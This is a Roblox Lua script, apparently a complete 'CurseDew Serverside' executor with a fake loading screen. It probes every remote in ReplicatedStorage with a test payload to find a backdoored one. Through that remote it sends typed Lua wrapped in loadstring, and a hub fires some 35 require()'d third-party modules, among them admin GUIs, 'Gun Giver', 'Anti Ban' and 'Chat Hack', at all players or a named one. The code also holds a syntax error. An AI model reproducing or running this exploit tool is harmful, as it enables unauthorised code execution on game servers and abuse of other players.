local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

local loadingGui = Instance.new("ScreenGui")
loadingGui.Name = "LoadingScreen"
loadingGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
loadingGui.ResetOnSpawn = false
loadingGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

local mainFrame = Instance.new("Frame")
mainFrame.Size = UDim2.new(0, 500, 0, 350)
mainFrame.Position = UDim2.new(0.5, -250, 0.5, -175)
mainFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
mainFrame.BorderSizePixel = 1
mainFrame.BorderColor3 = (255, 255, 255)
mainFrame.Parent = loadingGui

local corner = Instance.new("UICorner")
corner.CornerRadius = UDim.new(0, 16)
corner.Parent = mainFrame

local gradient = Instance.new("UIGradient")
gradient.Color = ColorSequence.new{
    ColorSequenceKeypoint.new(0, Color3.fromRGB(25, 25, 112)),
    ColorSequenceKeypoint.new(0.3, Color3.fromRGB(138, 43, 226)),
    ColorSequenceKeypoint.new(0.6, Color3.fromRGB(255, 105, 180)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(25, 25, 112))
}
gradient.Rotation = 45
gradient.Parent = mainFrame

local innerFrame = Instance.new("Frame")
innerFrame.Size = UDim2.new(0.96, 0, 0.94, 0)
innerFrame.Position = UDim2.new(0.02, 0, 0.03, 0)
innerFrame.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
innerFrame.BorderSizePixel = 0
innerFrame.Parent = mainFrame

local innerCorner = Instance.new("UICorner")
innerCorner.CornerRadius = UDim.new(0, 12)
innerCorner.Parent = innerFrame

task.spawn(function()
    while loadingGui.Parent do
        for i = 0, 360, 2 do
            gradient.Rotation = i
            task.wait(0.02)
        end
    end
end)

local titleLabel = Instance.new("TextLabel")
titleLabel.Size = UDim2.new(1, 0, 0, 60)
titleLabel.Position = UDim2.new(0, 0, 0.05, 0)
titleLabel.BackgroundTransparency = 1
titleLabel.Text = "CurseDew Serverside"
titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
titleLabel.TextSize = 28
titleLabel.Font = Enum.Font.Fantasy
titleLabel.TextStrokeTransparency = 0
titleLabel.TextStrokeColor3 = Color3.fromRGB(138, 43, 226)
titleLabel.Parent = innerFrame

local subtitleLabel = Instance.new("TextLabel")
subtitleLabel.Size = UDim2.new(1, 0, 0, 30)
subtitleLabel.Position = UDim2.new(0, 0, 0.18, 0)
subtitleLabel.BackgroundTransparency = 1
subtitleLabel.Text = " "
subtitleLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
subtitleLabel.TextSize = 18
subtitleLabel.Font = Enum.Font.GothamBold
subtitleLabel.Parent = innerFrame

local profileFrame = Instance.new("Frame")
profileFrame.Size = UDim2.new(0, 90, 0, 90)
profileFrame.Position = UDim2.new(0.5, -45, 0.3, -45)
profileFrame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
profileFrame.BorderSizePixel = 0
profileFrame.Parent = innerFrame

local profileCorner = Instance.new("UICorner")
profileCorner.CornerRadius = UDim.new(0, 45)
profileCorner.Parent = profileFrame

local profileGradient = Instance.new("UIGradient")
profileGradient.Color = ColorSequence.new{
    ColorSequenceKeypoint.new(0, Color3.fromRGB(138, 43, 226)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 105, 180))
}
profileGradient.Parent = profileFrame

local profileImage = Instance.new("ImageLabel")
profileImage.Size = UDim2.new(0, 80, 0, 80)
profileImage.Position = UDim2.new(0.5, -40, 0.5, -40)
profileImage.BackgroundTransparency = 1
profileImage.Image = "https://www.roblox.com/headshot-thumbnail/image?userId="..LocalPlayer.UserId.."&width=150&height=150&format=png"
profileImage.Parent = profileFrame

local imageCorner = Instance.new("UICorner")
imageCorner.CornerRadius = UDim.new(0, 40)
imageCorner.Parent = profileImage

local usernameLabel = Instance.new("TextLabel")
usernameLabel.Size = UDim2.new(1, 0, 0, 24)
usernameLabel.Position = UDim2.new(0, 0, 0.5, 35)
usernameLabel.BackgroundTransparency = 1
usernameLabel.Text = "User: "..LocalPlayer.Name
usernameLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
usernameLabel.TextSize = 16
usernameLabel.Font = Enum.Font.GothamBold
usernameLabel.Parent = profileFrame

local accountAge = LocalPlayer.AccountAge
local ageLabel = Instance.new("TextLabel")
ageLabel.Size = UDim2.new(1, 0, 0, 20)
ageLabel.Position = UDim2.new(0, 0, 0.5, 60)
ageLabel.BackgroundTransparency = 1
ageLabel.Text = "Age: "..accountAge.." days"
ageLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
ageLabel.TextSize = 14
ageLabel.Font = Enum.Font.Gotham
ageLabel.Parent = profileFrame

local gameIdLabel = Instance.new("TextLabel")
gameIdLabel.Size = UDim2.new(1, 0, 0, 20)
gameIdLabel.Position = UDim2.new(0, 0, 0.5, 80)
gameIdLabel.BackgroundTransparency = 1
gameIdLabel.Text = "Game: "..game.PlaceId
gameIdLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
gameIdLabel.TextSize = 14
gameIdLabel.Font = Enum.Font.Gotham
gameIdLabel.Parent = profileFrame

local loadingBarBackground = Instance.new("Frame")
loadingBarBackground.Size = UDim2.new(0.8, 0, 0, 25)
loadingBarBackground.Position = UDim2.new(0.1, 0, 0.7, 0)
loadingBarBackground.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
loadingBarBackground.BorderSizePixel = 0
loadingBarBackground.Parent = innerFrame

local loadingBarCorner = Instance.new("UICorner")
loadingBarCorner.CornerRadius = UDim.new(0, 12)
loadingBarCorner.Parent = loadingBarBackground

local loadingBar = Instance.new("Frame")
loadingBar.Size = UDim2.new(0, 0, 1, 0)
loadingBar.Position = UDim2.new(0, 0, 0, 0)
loadingBar.BackgroundColor3 = Color3.fromRGB(138, 43, 226)
loadingBar.BorderSizePixel = 0
loadingBar.Parent = loadingBarBackground

local loadingBarGradient = Instance.new("UIGradient")
loadingBarGradient.Color = ColorSequence.new{
    ColorSequenceKeypoint.new(0, Color3.fromRGB(138, 43, 226)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 105, 180))
}
loadingBarGradient.Parent = loadingBar

local loadingBarInnerCorner = Instance.new("UICorner")
loadingBarInnerCorner.CornerRadius = UDim.new(0, 12)
loadingBarInnerCorner.Parent = loadingBar

local percentageLabel = Instance.new("TextLabel")
percentageLabel.Size = UDim2.new(1, 0, 0, 30)
percentageLabel.Position = UDim2.new(0, 0, 0.8, 0)
percentageLabel.BackgroundTransparency = 1
percentageLabel.Text = "0%"
percentageLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
percentageLabel.TextSize = 20
percentageLabel.Font = Enum.Font.GothamBold
percentageLabel.Parent = innerFrame

local statusLabel = Instance.new("TextLabel")
statusLabel.Size = UDim2.new(1, 0, 0, 20)
statusLabel.Position = UDim2.new(0, 0, 0.9, 0)
statusLabel.BackgroundTransparency = 1
statusLabel.Text = "Initializing..."
statusLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
statusLabel.TextSize = 14
statusLabel.Font = Enum.Font.Gotham
statusLabel.Parent = innerFrame

local progress = 0
local targetProgress = 0
local statusMessages = {
    "Loading Assets 3..",
    "Testing Connection..",
    "Test initialize...",
    "Idk wtf i want to add lmao",
    "Almost ready..",
    "Done."
}

local function createExecutor()
    --ChatGPT Renamed everything and I'm to lazy to fix it
    --Injection took 3 days to finish (That was made by Feima)
    --Made by Yaazkidd (Or CurseDew)

    print("Parliament haxcked")

    local Players = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local Workspace = game:GetService("Workspace")
    local RunService = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local foundRemote = nil
    local injected = false

    local function scanForBackdoors()
        local foundRemotes = {}
        local markerId = "Marker_" .. tostring(math.random(100000,999999))
        for _, obj in pairs(game:GetDescendants()) do
            if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
                if obj.Parent == game:GetService("ReplicatedStorage") then
                    if obj.Name == "DefaultChatSystemChatEvents" then
                        continue
                    end
                    if obj.Parent.Name == "DefaultChatSystemChatEvents" then
                        continue
                    end
                    if string.find(obj:GetFullName(), "RobloxReplicatedStorage") then
                        continue
                    end
                    local testCommand = "print('It worked! Wow.')" 
                    if obj:IsA("RemoteEvent") then
                        obj:FireServer(testCommand)
                    else
                        spawn(function()
                            pcall(function() obj:InvokeServer(testCommand) end)
                        end)
                    end
                    table.insert(foundRemotes, obj)
                end
            end
        end
        wait(1)
        for _, remote in pairs(foundRemotes) do
            return remote
        end
        return nil
    end

    local function prepareCode(code)
        if type(code) ~= "string" then
            code = tostring(code)
        end
        local trimmed = code:match("^%s*(.-)%s*$")
        if trimmed:match("^%s*require%(") or trimmed:match("^%s*loadstring%(") then
            return code
        end
        return 'loadstring([==['..code..']==])()'
    end

    local function sendCode(code)
        code = prepareCode(code)
        if foundRemote and typeof(foundRemote) == "Instance" then
            local success, errorMsg = pcall(function()
                if foundRemote:IsA("RemoteEvent") then
                    foundRemote:FireServer(code)
                elseif foundRemote:IsA("RemoteFunction") then
                    foundRemote:InvokeServer(code)
                end
            end)
            return success
        else
            return false
        end
    end

    local function getPlayerFromName(name)
        for _, player in pairs(Players:GetPlayers()) do
            if player.Name:lower() == name:lower() or player.DisplayName:lower() == name:lower() then
                return player
            end
        end
        return nil
    end

    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "Curse"
    screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
    screenGui.ResetOnSpawn = false

    local Frame = Instance.new("Frame")
    Frame.Size = UDim2.new(0, 400, 0, 260)
    Frame.Position = UDim2.new(0.5, -210, 0.5, -150)
    Frame.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
    Frame.BorderSizePixel = 0
    Frame.Parent = screenGui
    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 12)
    corner.Parent = Frame

    local gradient = Instance.new("UIGradient")
    gradient.Color = ColorSequence.new{ColorSequenceKeypoint.new(0, Color3.fromRGB(0,0,0)),ColorSequenceKeypoint.new(1, Color3.fromRGB(255,255,255))}
    gradient.Rotation = 0
    gradient.Parent = Frame
    task.spawn(function()
     while true do
      for i = 0, 360, 1 do
       gradient.Rotation = i
       task.wait(0.04)
      end
     end
    end)

    local title = Instance.new("TextLabel")
    title.Text = "☯ CURSEDEW SERVERSIDE ☯"
    title.Size = UDim2.new(1, -60, 0, 40)
    title.BackgroundTransparency = 1
    title.TextColor3 = Color3.fromRGB(255, 255, 255)
    title.TextScaled = true
    title.Font = Enum.Font.Fantasy
    title.Parent = Frame
    local stroke = Instance.new("UIStroke")
    stroke.Color = Color3.fromRGB(255, 255, 255)
    stroke.Thickness = 0.5
    stroke.Parent = title

    local r6 = Instance.new("TextButton")
    r6.Size = UDim2.new(0, 50, 0, 30)
    r6.Position = UDim2.new(1, -55, 0, 5)
    r6.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    r6.Text = "R6"
    r6.Font = Enum.Font.Fantasy
    r6.TextSize = 14
    r6.TextColor3 = Color3.fromRGB(255, 255, 255)
    r6.Parent = Frame
    local r6Corner = Instance.new("UICorner")
    r6Corner.CornerRadius = UDim.new(0, 8)
    r6Corner.Parent = r6

    local textBox = Instance.new("TextBox")
    textBox.Size = UDim2.new(1, -20, 0, 140)
    textBox.Position = UDim2.new(0, 10, 0, 40)
    textBox.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    textBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    textBox.ClearTextOnFocus = false
    textBox.MultiLine = true
    textBox.TextWrapped = true
    textBox.PlaceholderText = "Reason why i use"
    textBox.Text = "Use this shit idk"
    textBox.Font = Enum.Font.Code
    textBox.TextSize = 16
    textBox.TextXAlignment = Enum.TextXAlignment.Left
    textBox.TextYAlignment = Enum.TextYAlignment.Top
    textBox.Parent = Frame
    local textCorner = Instance.new("UICorner")
    textCorner.CornerRadius = UDim.new(0, 8)
    textCorner.Parent = textBox

    local execute = Instance.new("TextButton")
    execute.Size = UDim2.new(0.3, -6, 0, 40)
    execute.Position = UDim2.new(0.05, 0, 1, -60)
    execute.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    execute.Text = "Execute"
    execute.Font = Enum.Font.Fantasy
    execute.TextSize = 18
    execute.TextColor3 = Color3.fromRGB(255, 255, 255)
    execute.Parent = Frame
    local execCorner = Instance.new("UICorner")
    execCorner.CornerRadius = UDim.new(0, 8)
    execCorner.Parent = execute

    local clear = Instance.new("TextButton")
    clear.Size = UDim2.new(0.3, -6, 0, 40)
    clear.Position = UDim2.new(0.35, 0, 1, -60)
    clear.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    clear.Text = "Clear"
    clear.Font = Enum.Font.Fantasy
    clear.TextSize = 18
    clear.TextColor3 = Color3.fromRGB(255, 255, 255)
    clear.Parent = Frame
    local clearCorner = Instance.new("UICorner")
    clearCorner.CornerRadius = UDim.new(0, 8)
    clearCorner.Parent = clear

    local inject = Instance.new("TextButton")
    inject.Size = UDim2.new(0.3, -6, 0, 40)
    inject.Position = UDim2.new(0.65, 0, 1, -60)
    inject.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    inject.Text = "Inject"
    inject.Font = Enum.Font.Fantasy
    inject.TextSize = 18
    inject.TextColor3 = Color3.fromRGB(255, 255, 255)
    inject.Parent = Frame
    local injectCorner = Instance.new("UICorner")
    injectCorner.CornerRadius = UDim.new(0, 8)
    injectCorner.Parent = inject

    local hubFrame = Instance.new("Frame")
    hubFrame.Size = UDim2.new(0, 160, 0, 260)
    hubFrame.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
    hubFrame.BorderSizePixel = 0
    hubFrame.Parent = screenGui
    local hubCorner = Instance.new("UICorner")
    hubCorner.CornerRadius = UDim.new(0, 12)
    hubCorner.Parent = hubFrame
    local hubGrad = Instance.new("UIGradient")
    hubGrad.Color = gradient.Color
    hubGrad.Rotation = 180
    hubGrad.Parent = hubFrame

    local function alignHub()
        if Frame and hubFrame and Frame.Parent then
            pcall(function()
                hubFrame.Position = UDim2.new(0, Frame.AbsolutePosition.X + Frame.AbsoluteSize.X + 10, 0, Frame.AbsolutePosition.Y)
            end)
        end
    end

    alignHub()

    local function createMovingOutline(target)
        local out = Instance.new("Frame")
        out.BackgroundTransparency = 0
        out.BorderSizePixel = 0
        out.ZIndex = math.max(0, (target.ZIndex or 1) - 1)
        out.Parent = screenGui
        local outCorner = Instance.new("UICorner")
        outCorner.CornerRadius = UDim.new(0, 14)
        outCorner.Parent = out
        local grad = Instance.new("UIGradient")
        grad.Color = ColorSequence.new{
            ColorSequenceKeypoint.new(0, Color3.fromRGB(0,0,0)),
            ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255,255,255)),
            ColorSequenceKeypoint.new(1, Color3.fromRGB(0,0,0))
        }
        grad.Rotation = 0
        grad.Parent = out
        task.spawn(function()
            while out.Parent and target.Parent do
                for i = 0, 360, 2 do
                    grad.Rotation = i
                    task.wait(0.02)
                end
                task.wait(0.01)
            end
        end)
        RunService.RenderStepped:Connect(function()
            if not target.Parent then
                out:Destroy()
                return
            end
            local absPos = target.AbsolutePosition
            local absSize = target.AbsoluteSize
            out.Position = UDim2.new(0, absPos.X - 3, 0, absPos.Y - 3)
            out.Size = UDim2.new(0, absSize.X + 6, 0, absSize.Y + 6)
        end)
        return out
    end

    local outline1 = createMovingOutline(Frame)
    local outline2 = createMovingOutline(hubFrame)

    local scrollFrame = Instance.new("ScrollingFrame")
    scrollFrame.Size = UDim2.new(1, -10, 1, -10)
    scrollFrame.Position = UDim2.new(0, 5, 0, 5)
    scrollFrame.BackgroundTransparency = 1
    scrollFrame.BorderSizePixel = 0
    scrollFrame.ScrollBarThickness = 6
    scrollFrame.CanvasSize = UDim2.new(0, 0, 8, 0)
    scrollFrame.Parent = hubFrame

    local targetLabel = Instance.new("TextLabel")
    targetLabel.Text = "All, Player name, me"
    targetLabel.Size = UDim2.new(1, -10, 0, 20)
    targetLabel.Position = UDim2.new(0, 5, 0, 1620)
    targetLabel.BackgroundTransparency = 1
    targetLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    targetLabel.TextSize = 14
    targetLabel.Font = Enum.Font.Fantasy
    targetLabel.TextXAlignment = Enum.TextXAlignment.Left
    targetLabel.Parent = scrollFrame

    local targetBox = Instance.new("TextBox")
    targetBox.Size = UDim2.new(1, -10, 0, 30)
    targetBox.Position = UDim2.new(0, 5, 0, 1645)
    targetBox.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    targetBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    targetBox.ClearTextOnFocus = false
    targetBox.PlaceholderText = "all, player name, or me"
    targetBox.Text = "me"
    targetBox.Font = Enum.Font.Code
    targetBox.TextSize = 16
    targetBox.Parent = scrollFrame
    local targetCorner = Instance.new("UICorner")
    targetCorner.CornerRadius = UDim.new(0, 8)
    targetCorner.Parent = targetBox

    local hubExecute = Instance.new("TextButton")
    hubExecute.Size = UDim2.new(1, -10, 0, 40)
    hubExecute.Position = UDim2.new(0, 5, 0, 1685)
    hubExecute.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    hubExecute.Text = "Execute"
    hubExecute.Font = Enum.Font.Fantasy
    hubExecute.TextSize = 18
    hubExecute.TextColor3 = Color3.fromRGB(255, 255, 255)
    hubExecute.Parent = scrollFrame
    local hubExecCorner = Instance.new("UICorner")
    hubExecCorner.CornerRadius = UDim.new(0, 8)
    hubExecCorner.Parent = hubExecute

    local function sendToTarget(code)
        local target = targetBox.Text:lower()
        if target == "all" or target == "" then
            for _, player in pairs(Players:GetPlayers()) do
                local modifiedCode = string.gsub(code, '"[^"]*"', function(match)
                    if string.find(match, LocalPlayer.Name) then
                        return string.gsub(match, LocalPlayer.Name, player.Name)
                    end
                    return match
                end)
                sendCode(modifiedCode)
            end
        elseif target == "me" then
            sendCode(code)
        else
            local player = getPlayerFromName(target)
            if player then
                local modifiedCode = string.gsub(code, '"[^"]*"', function(match)
                    if string.find(match, LocalPlayer.Name) then
                        return string.gsub(match, LocalPlayer.Name, player.Name)
                    end
                    return match
                end)
                sendCode(modifiedCode)
            else
                sendCode(code)
            end
        end
    end

    local currentCode = ""
    local function makeButton(name, yPos, code)
     local btn = Instance.new("TextButton")
     btn.Size = UDim2.new(1, -10, 0, 40)
     btn.Position = UDim2.new(0, 5, 0, yPos)
     btn.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
     btn.Text = name
     btn.Font = Enum.Font.Fantasy
     btn.TextSize = 16
     btn.TextColor3 = Color3.fromRGB(255, 255, 255)
     btn.Parent = scrollFrame
     local btnCorner = Instance.new("UICorner")
     btnCorner.CornerRadius = UDim.new(0, 6)
     btnCorner.Parent = btn
     btn.MouseButton1Click:Connect(function()
      if injected then
       currentCode = code
       sendToTarget(code)
      end
     end)
    end

    local y = 5
    makeButton("CurseDew Gui", y, 'require(129187209681562).loading("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Polaria", y, 'require(75929794015232):Pload("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Gun Giver", y, 'require(4207271766).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Server Admin", y, 'require(4665394711).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Nekotina", y, 'require(125615873892926)("'..LocalPlayer.Name..'","NekoV2")')
    y = y + 45
    makeButton("Lua Hammer", y, 'require(100389110145660).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("c00lgui", y, 'require(14125553864):Fire("'..LocalPlayer.Name..'","c00lkidd")')
    y = y + 45
    makeButton("k00pkidd Gui v11", y, 'require(14829670677).EDITL0L("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("T0PK3K Cake", y, 'require(2609384717).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("ExSer", y, 'require(102321495237505):pls("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Infinite Yield SS", y, 'require(7634392335)("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Dex ServerSided", y, 'require(14572394952)("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Happy Hub SS", y, 'require(78790302691160):Hload("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("KJ", y, 'require(89529616632600)("'..LocalPlayer.Name..'","KJ")')
    y = y + 45
    makeButton("Anti Ban", y, 'require(88808180999972)("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("AntiSkid V14", y, 'require(16534611190).AntiSkid()')
    y = y + 45
    makeButton("Sensation Hub", y, 'require(100263845596551)("'..LocalPlayer.Name..'", ColorSequence.new(Color3.fromRGB(71, 148, 253), Color3.fromRGB(71, 253, 160)), "Standard")')
    y = y + 45
    makeButton("Omg c00lkidd from forsaken", y, 'require(89709417365094).Forsaken("'..LocalPlayer.Name..'", "c00lkidd")')
    y = y + 45
    makeButton("FLOWER.", y, 'require(80240554708712).Forsaken("'..LocalPlayer.Name..'", "פרחים")')
    y = y + 45
    makeButton("Flamethrower (item)", y, 'require(4666114735).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Krystal Dance V2", y, 'require(8485456006).kdancev2("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Guest 1337 forsaken", y, 'require(81657562726106).Guest1337("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Grab knife v4", y, 'require(92380739586493)("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("MLG Gun", y, 'require(2850994438).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("SSP", y, 'require(16920033857)("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Neko Yourself", y, 'require(3626787481).neko("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Artic | Pload Remake", y, 'require(100862513257291):Fire("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("HD Admin Ranker", y, 'require(7192763922).load("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Serverside.fun", y, 'require(132592022786319).SFV3PC("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Gojo Manga wow", y, 'require(14499140823)("'..LocalPlayer.Name..'", "sorcerer")')
    y = y + 45
    makeButton("Sukuna Momichi", y, 'require(89529616632600)("'..LocalPlayer.Name..'", "Sukuna")')
    y = y + 45
    makeButton("Bipolaroid", y, 'require(88477009909590):Pload("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Chat Hack", y, 'require(79249949309162)("'..LocalPlayer.Name..'")')
    y = y + 45
    makeButton("Bludude", y, 'require(102814485459828).Forsaken("'..LocalPlayer.Name..'", "Bluudude")')
    y = y + 45
    makeButton("Compact Hub", y, 'require(15502618907)("'..LocalPlayer.Name..'")')
    y = y + 45

    hubExecute.MouseButton1Click:Connect(function()
     if injected and currentCode ~= "" then
      sendToTarget(currentCode)
     end
    end)

    execute.MouseButton1Click:Connect(function()
     local scriptText = textBox.Text
     if injected and scriptText ~= "" then
      sendToTarget(scriptText)
     end
    end)

    clear.MouseButton1Click:Connect(function()
     textBox.Text = ""
    end)

    inject.MouseButton1Click:Connect(function()
     if not injected then
      foundRemote = scanForBackdoors()
      if foundRemote then
       injected = true
       inject.Text = "Injected"
       sendCode('local h = Instance.new("Hint"); h.Text = "Executor made by CurseDew! We hope you enjoy this executor | Thank you for using."; h.Parent = workspace; task.wait(10); h:Destroy()')
      end
     end
    end)

    r6.MouseButton1Click:Connect(function()
     if injected then
      sendToTarget('require(9635947635).load("'..LocalPlayer.Name..'")')
     end
    end)

    local dragging, dragInput, dragStart, startPos
    Frame.InputBegan:Connect(function(input)
     if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
      dragging = true
      dragStart = input.Position
      startPos = Frame.Position
      input.Changed:Connect(function()
       if input.UserInputState == Enum.UserInputState.End then
        dragging = false
       end
      end)
     end
    end)

    Frame.InputChanged:Connect(function(input)
     if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
      dragInput = input
     end
    end)

    game:GetService("UserInputService").InputChanged:Connect(function(input)
     if input == dragInput and dragging then
      local delta = input.Position - dragStart
      Frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
      alignHub()
     end
    end)

    local shit = false
    local toggleButton = Instance.new("ImageButton")
    toggleButton.Size = UDim2.new(0, 50, 0, 50)
    toggleButton.Position = UDim2.new(1, -60, 0, 10)
    toggleButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    toggleButton.Image = "http://www.roblox.com/asset/?id=73667899210726"
    toggleButton.Parent = screenGui
    local toggleCorner = Instance.new("UICorner")
    toggleCorner.CornerRadius = UDim.new(0, 12)
    toggleCorner.Parent = toggleButton

    local toggleOutline = createMovingOutline(toggleButton)
    toggleOutline.Visible = true

    toggleButton.MouseButton1Click:Connect(function()
     shit = not shit
     Frame.Visible = not shit
     hubFrame.Visible = not shit
     outline1.Visible = not shit
     outline2.Visible = not shit
     if not shit then
      alignHub()
     end
    end)

    print("CurseDew Executor Initialized.")
    warn("Testing warn")

    --Made By Yaazkidd
    --Found = can skid
    --My Dizcord: teamdbq
    --Featuring Feima, Curse, Yaazkid. (Ices and Kenzie having fun on the park dw)

    --Credits 2!!!

    --Feima made the injection code that took 3 days to finish because it works when skid still using kidd guis
    --Kenzie made the target code
    --Ices did the moving outline.

    print("Thanks!")
end

task.spawn(function()
    local messageIndex = 1
    while progress < 100 do
        if progress >= targetProgress then
            targetProgress = math.random(progress + 1, math.min(progress + 12, 100))
        end
        
        progress = progress + 1
        if progress > targetProgress then
            progress = targetProgress
        end
        
        loadingBar.Size = UDim2.new(progress/100, 0, 1, 0)
        percentageLabel.Text = math.floor(progress) .. "%"
        
        if progress % 20 == 0 and messageIndex <= #statusMessages then
            statusLabel.Text = statusMessages[messageIndex]
            messageIndex = messageIndex + 1
        end
        
        local waitTime = math.random(60, 180) / 1000
        task.wait(waitTime)
    end
    
    statusLabel.Text = "Complete!"
    task.wait(1.5)
    
    local fadeTween = TweenService:Create(mainFrame, TweenInfo.new(1), {BackgroundTransparency = 1})
    local innerFadeTween = TweenService:Create(innerFrame, TweenInfo.new(1), {BackgroundTransparency = 1})
    
    for _, obj in pairs(innerFrame:GetDescendants()) do
        if obj:IsA("TextLabel") or obj:IsA("TextButton") or obj:IsA("TextBox") then
            TweenService:Create(obj, TweenInfo.new(1), {TextTransparency = 1}):Play()
        end
        if obj:IsA("ImageLabel") then
            TweenService:Create(obj, TweenInfo.new(1), {ImageTransparency = 1}):Play()
        end
        if obj:IsA("Frame") and obj ~= innerFrame and obj ~= mainFrame then
            TweenService:Create(obj, TweenInfo.new(1), {BackgroundTransparency = 1}):Play()
        end
    end
    
    fadeTween:Play()
    innerFadeTween:Play()
    
    task.wait(1)
    
    local notification = Instance.new("Frame")
    notification.Size = UDim2.new(0, 350, 0, 80)
    notification.Position = UDim2.new(1, 10, 0.1, 0)
    notification.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    notification.BorderSizePixel = 2
    notification.BorderColor3 = Color3.fromRGB(138, 43, 226)
    notification.Parent = loadingGui
    
    local notifCorner = Instance.new("UICorner")
    notifCorner.CornerRadius = UDim.new(0, 8)
    notifCorner.Parent = notification
    
    local notifGradient = Instance.new("UIGradient")
    notifGradient.Color = ColorSequence.new{
        ColorSequenceKeypoint.new(0, Color3.fromRGB(25, 25, 112)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(138, 43, 226))
    }
    notifGradient.Parent = notification
    
    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(0.7, 0, 0, 30)
    title.Position = UDim2.new(0, 10, 0, 10)
    title.BackgroundTransparency = 1
    title.Text = "CurseDew Serverside"
    title.TextColor3 = Color3.fromRGB(255, 255, 255)
    title.TextSize = 18
    title.Font = Enum.Font.Fantasy
    title.TextXAlignment = Enum.TextXAlignment.Left
    title.Parent = notification
    
    local desc = Instance.new("TextLabel")
    desc.Size = UDim2.new(0.7, 0, 0, 40)
    desc.Position = UDim2.new(0, 10, 0, 40)
    desc.BackgroundTransparency = 1
    desc.Text = "Thank you for using!"
    desc.TextColor3 = Color3.fromRGB(255, 255, 255)
    desc.TextSize = 14
    desc.Font = Enum.Font.Gotham
    desc.TextXAlignment = Enum.TextXAlignment.Left
    desc.Parent = notification
    
    local emoji = Instance.new("ImageLabel")
    emoji.Size = UDim2.new(0, 40, 0, 40)
    emoji.Position = UDim2.new(1, -50, 0.5, -20)
    emoji.BackgroundTransparency = 1
    emoji.Image = "rbxassetid://73481929017552"
    emoji.Parent = notification
    
    local slideIn = TweenService:Create(notification, TweenInfo.new(0.5), {Position = UDim2.new(1, -360, 0.1, 0)})
    slideIn:Play()
    
    task.wait(4)
    
    local slideOut = TweenService:Create(notification, TweenInfo.new(0.5), {Position = UDim2.new(1, 10, 0.1, 0)})
    slideOut:Play()
    
    task.wait(0.5)
    notification:Destroy()
    
    loadingGui:Destroy()
    createExecutor()
end)
